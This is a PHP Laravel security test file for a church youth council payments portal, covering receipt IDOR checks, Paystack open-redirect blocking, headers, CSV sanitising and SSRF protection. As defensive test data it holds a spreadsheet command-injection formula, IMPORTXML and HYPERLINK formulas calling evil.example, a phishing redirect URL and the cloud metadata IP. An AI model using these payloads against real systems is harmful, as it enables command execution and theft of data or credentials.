<?php

declare(strict_types=1);

namespace Tests\Feature\Security;

use App\Models\User;
use App\Modules\Contributions\Services\MonthlyDuesService;
use App\Modules\Membership\Enums\MemberStatus;
use App\Modules\Membership\Models\Member;
use App\Modules\Membership\Models\MemberAccount;
use App\Modules\Notifications\DTOs\SmsMessage;
use App\Modules\Notifications\Providers\Sms\GenericHttpSmsGateway;
use App\Modules\Payments\Models\Payment;
use App\Modules\Reporting\Services\ReportingService;
use App\Support\Security\PycRole;
use App\Support\Shared\SystemSettingService;
use Database\Seeders\DatabaseSeeder;
use Illuminate\Foundation\Testing\RefreshDatabase;
use Illuminate\Support\Facades\Http;
use Tests\TestCase;

class ReceiptsPaystackAndOwaspHardeningTest extends TestCase
{
    use RefreshDatabase;

    protected function setUp(): void
    {
        parent::setUp();
        $this->seed(DatabaseSeeder::class);
        config()->set('notifications.email.mailer', 'array');
    }

    public function test_official_receipt_is_previewable_and_downloadable_with_church_logo_and_blocks_idor(): void
    {
        config()->set('pyc.payments.paystack.secret_key', 'sk_test_pyc_secret');

        [$userA, $memberA] = $this->createPortalMember('PYC-2026-0101', 'Senanu', 'Kwadzode', 'senanu@example.org', '+233505689607');
        [$userB] = $this->createPortalMember('PYC-2026-0102', 'Afua', 'Gyekye', 'afua@example.org', '+233203918424');

        app(MonthlyDuesService::class)->generate(now()->format('Y-m'));

        // Verify built-in St. Cecilia Catholic Church Youth Council logo is active & embedded as base64 PNG data URI
        $branding = app(SystemSettingService::class)->branding();
        $this->assertStringContainsString('images/st-cecilia-pyc-logo.png', (string) $branding['logo_url']);
        $this->assertStringStartsWith('data:image/png;base64,', (string) $branding['logo_data_uri']);

        Http::fake([
            'https://api.paystack.co/transaction/initialize' => Http::response([
                'status' => true,
                'data' => [
                    'authorization_url' => 'https://checkout.paystack.com/pay_test_101',
                    'access_code' => 'acc_101',
                    'reference' => '',
                ],
            ], 200),
            'https://api.paystack.co/transaction/verify/*' => Http::response([
                'status' => true,
                'data' => [
                    'id' => 770101,
                    'status' => 'success',
                    'amount' => 1000,
                    'currency' => 'GHS',
                ],
            ], 200),
        ]);

        $obligationId = (int) $memberA->obligations()->value('id');

        // Member A initializes Paystack checkout selecting their obligation
        $initResp = $this->actingAs($userA)
            ->post(route('member.payments.initialize'), [
                'amount_ghs' => '10.00',
                'obligation_ids' => [$obligationId],
            ]);

        $initResp->assertRedirect('https://checkout.paystack.com/pay_test_101');
        $payment = Payment::query()->where('member_id', $memberA->id)->firstOrFail();

        // Member B attempting IDOR on Member A's callback is strictly blocked (403)
        $this->actingAs($userB)
            ->get(route('member.payments.callback', ['trxref' => $payment->reference]))
            ->assertForbidden();

        // Member A completes callback (?trxref=...) -> redirected directly to Official Receipt Preview!
        $callbackResp = $this->actingAs($userA)
            ->get(route('member.payments.callback', ['trxref' => $payment->reference]));

        $payment->refresh();
        $this->assertNotNull($payment->receipt);
        $callbackResp->assertRedirect(route('payments.receipt.show', $payment));

        // Official Receipt Preview renders St. Cecilia logo, receipt number, journal number & verification code
        $this->actingAs($userA)
            ->get(route('payments.receipt.show', $payment))
            ->assertOk()
            ->assertSee($payment->receipt->receipt_number)
            ->assertSee('St. Cecilia Catholic Church')
            ->assertSee('st-cecilia-pyc-logo.png', false)
            ->assertSee('Download Official PDF');

        // Both inline PDF preview (?inline=1) and attachment PDF download succeed for owner
        $inlinePdf = $this->actingAs($userA)->get(route('payments.receipt.pdf', [$payment, 'inline' => 1]));
        $inlinePdf->assertOk()->assertHeader('content-type', 'application/pdf');

        $downloadPdf = $this->actingAs($userA)->get(route('payments.receipt.pdf', $payment));
        $downloadPdf->assertOk()->assertHeader('content-type', 'application/pdf');

        // Member B is strictly forbidden from previewing or downloading Member A's receipt (OWASP A01 IDOR)
        $this->actingAs($userB)->get(route('payments.receipt.show', $payment))->assertForbidden();
        $this->actingAs($userB)->get(route('payments.receipt.pdf', $payment))->assertForbidden();
    }

    public function test_paystack_blocks_open_redirect_and_local_sandbox_simulator_completes_end_to_end(): void
    {
        [$user, $member] = $this->createPortalMember('PYC-2026-0103', 'Qhobhie', 'Evonlah', 'qhobhie@example.org', '+233533467014');
        app(MonthlyDuesService::class)->generate(now()->format('Y-m'));

        // 1) Untrusted checkout redirect host from tampered upstream response is blocked (Open Redirect defense)
        config()->set('pyc.payments.paystack.secret_key', 'sk_test_pyc_secret');
        Http::fake([
            'https://api.paystack.co/transaction/initialize' => Http::response([
                'status' => true,
                'data' => [
                    'authorization_url' => 'https://evil-phishing.example/steal-card',
                    'access_code' => 'bad',
                    'reference' => '',
                ],
            ], 200),
        ]);

        $this->from(route('member.payments'))
            ->actingAs($user)
            ->post(route('member.payments.initialize'), ['amount_ghs' => '10.00'])
            ->assertRedirect(route('member.payments'))
            ->assertSessionHasErrors('payment');

        // 2) Local Sandbox Simulator (when PAYSTACK_SECRET_KEY is empty in non-production) works end-to-end
        config()->set('pyc.payments.paystack.secret_key', '');

        $sandboxInit = $this->actingAs($user)
            ->post(route('member.payments.initialize'), ['amount_ghs' => '10.00']);

        $sandboxPayment = Payment::query()->where('member_id', $member->id)->latest('id')->firstOrFail();
        $sandboxInit->assertRedirect(route('member.payments.sandbox', ['reference' => $sandboxPayment->reference]));

        $this->actingAs($user)
            ->get(route('member.payments.sandbox', ['reference' => $sandboxPayment->reference]))
            ->assertOk()
            ->assertSee('Paystack Secure Checkout');

        $completeResp = $this->actingAs($user)
            ->post(route('member.payments.sandbox.complete', ['reference' => $sandboxPayment->reference]), [
                'outcome' => 'success',
                'channel' => 'mobile_money',
            ]);

        $completeResp->assertRedirect(route('member.payments.callback', [
            'reference' => $sandboxPayment->reference,
            'trxref' => $sandboxPayment->reference,
        ]));

        $this->actingAs($user)
            ->get(route('member.payments.callback', ['reference' => $sandboxPayment->reference]))
            ->assertRedirect(route('payments.receipt.show', $sandboxPayment));

        $this->assertSame('posted', $sandboxPayment->fresh()?->payment_status);
        $this->assertNotNull($sandboxPayment->fresh()?->receipt);
    }

    public function test_owasp_hardening_prevents_version_exposure_recovery_code_leak_csv_injection_and_ssrf(): void
    {
        // 1) Public API & security headers never expose version numbers, PHP/server banners, or cipher secrets
        $statusResp = $this->getJson('/api/v1/status');
        $statusResp->assertOk()
            ->assertJsonMissingPath('data.version')
            ->assertHeader('Content-Security-Policy')
            ->assertHeader('Cross-Origin-Opener-Policy', 'same-origin')
            ->assertHeader('X-Permitted-Cross-Domain-Policies', 'none');

        $this->assertFalse($statusResp->headers->has('X-Powered-By'));

        // 2) Confirmed 2FA user visiting /profile/security does NOT have decrypted recovery codes exposed in HTML,
        //    and authenticated pages enforce Cache-Control: no-store
        $admin = User::factory()->withConfirmedTwoFactor()->create();
        $admin->assignRole(PycRole::SuperAdministrator->value);

        $secResp = $this->actingAs($admin)->get(route('profile.security'));
        $secResp->assertOk()
            ->assertDontSee('code-one-1111')
            ->assertSee('Encrypted single-use recovery codes are active and hidden');
        $this->assertStringContainsString('no-store', (string) $secResp->headers->get('Cache-Control'));

        // Executive Summary PDF downloads cleanly for authorized officer and blocks ordinary member (403)
        $this->actingAs($admin)
            ->get(route('reports.executive-summary'))
            ->assertOk()
            ->assertHeader('content-type', 'application/pdf');

        [$ordinaryUser] = $this->createPortalMember('PYC-2026-0199', 'Mark', 'Asare', 'mark@example.org', '+233597281551');
        $this->actingAs($ordinaryUser)
            ->get(route('reports.executive-summary'))
            ->assertForbidden();

        // 3) CSV Formula Injection neutralization
        $sanitized = ReportingService::sanitizeCsvRow([
            "=CMD|' /C calc'!A0",
            '+SUM(1,2)',
            '@IMPORTXML("http://evil.example")',
            '-HYPERLINK("http://evil.example")',
            '-25.50',
            'Normal Text',
        ]);

        $this->assertSame("'=CMD|' /C calc'!A0", $sanitized[0]);
        $this->assertSame("'+SUM(1,2)", $sanitized[1]);
        $this->assertSame("'@IMPORTXML(\"http://evil.example\")", $sanitized[2]);
        $this->assertSame("'-HYPERLINK(\"http://evil.example\")", $sanitized[3]);
        $this->assertSame('-25.50', $sanitized[4]);
        $this->assertSame('Normal Text', $sanitized[5]);

        // 4) Outbound SMS Gateway SSRF protection blocks cloud metadata IPs
        config()->set('notifications.sms.generic_http.endpoint', 'http://169.254.169.254/latest/meta-data/');
        $smsResult = app(GenericHttpSmsGateway::class)->send(new SmsMessage(
            recipient: '+233241234567',
            body: 'Test',
        ));
        $this->assertFalse($smsResult->accepted);
    }

    /**
     * @return array{0: User, 1: Member}
     */
    private function createPortalMember(string $memberNo, string $first, string $last, string $email, string $phone): array
    {
        $user = User::factory()->create([
            'name' => "{$first} {$last}",
            'email' => $email,
            'phone' => $phone,
            'status' => 'active',
        ]);
        $user->assignRole(PycRole::Member->value);

        $member = Member::query()->create([
            'member_number' => $memberNo,
            'first_name' => $first,
            'last_name' => $last,
            'email' => $email,
            'phone' => $phone,
            'status' => MemberStatus::Active->value,
            'joined_at' => '2026-01-01',
        ]);

        MemberAccount::query()->create([
            'member_id' => $member->id,
            'user_id' => $user->id,
            'status' => 'active',
            'activated_at' => now(),
        ]);

        return [$user, $member];
    }
}
